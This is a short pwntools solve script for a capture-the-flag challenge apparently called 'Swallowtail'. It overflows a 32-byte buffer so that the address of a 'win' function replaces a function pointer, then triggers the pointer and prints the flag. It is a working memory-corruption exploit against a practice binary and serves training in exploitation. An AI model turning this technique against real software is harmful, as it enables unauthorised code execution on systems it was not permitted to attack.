#!/usr/bin/env python3
"""Swallowtail exploit: local by default, or REMOTE HOST=... PORT=13337."""
from pathlib import Path
from pwn import *

HERE = Path(__file__).resolve().parent
PROJECT = HERE if (HERE / "dist" / "chall").is_file() else HERE.parent
CHALLENGE_BIN = PROJECT / "dist" / "chall"
RUN_DIR = PROJECT / "src" if (PROJECT / "src" / "flag.txt").is_file() else PROJECT
if (HERE / "flag.txt").is_file():
    RUN_DIR = HERE

context.binary = elf = ELF(str(CHALLENGE_BIN), checksec=False)
context.log_level = "info"


def start():
    if args.REMOTE:
        return remote(args.HOST or "127.0.0.1", int(args.PORT or 13337))
    return process(elf.path, cwd=str(RUN_DIR))


io = start()

# magic[32] fills the buffer; the next 8 bytes replace incantation on x86-64.
payload = b"A" * 32 + p64(elf.symbols["win"])
io.sendlineafter(b"> ", payload)
io.sendlineafter(b"> ", b"cast")

# Read through the next prompt so the full flag line is printed regardless of its prefix.
output = io.recvuntil(b"> ")
print(output.decode(errors="replace"), end="")
io.close()
